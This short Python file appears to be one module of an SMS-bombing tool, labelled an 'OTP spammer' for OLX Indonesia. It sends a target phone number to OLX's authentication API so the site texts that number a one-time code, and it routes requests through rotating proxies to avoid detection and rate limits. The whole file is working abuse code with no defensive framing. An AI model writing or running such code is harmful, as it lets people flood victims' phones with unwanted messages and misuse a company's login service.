"""
OLX.co.id OTP spammer (Indonesia).
Refactored from original src/olx.py.
"""
import requests
from src.base import BaseSpammer


class OlxSpammer(BaseSpammer):
    name = "OLX"
    country = "ID"

    _URL = "https://www.olx.co.id/api/auth/authenticate"

    def _normalize(self, phone: str) -> str:
        if phone.startswith("0"):
            return phone[1:]
        if phone.startswith("62"):
            return phone[2:]
        return phone

    def send(self, phone: str) -> bool:
        num = self._normalize(phone)
        payload = {"grantType": "phone", "phone": f"+62{num}", "language": "id"}
        try:
            proxies = None
            if self.proxy:
                p = self.proxy.get_proxy()
                if p:
                    proxies = {"http": p, "https": p}
            r = requests.post(self._URL, json=payload, proxies=proxies, timeout=10)
            return r.json().get("status") == "PENDING"
        except Exception:
            return False
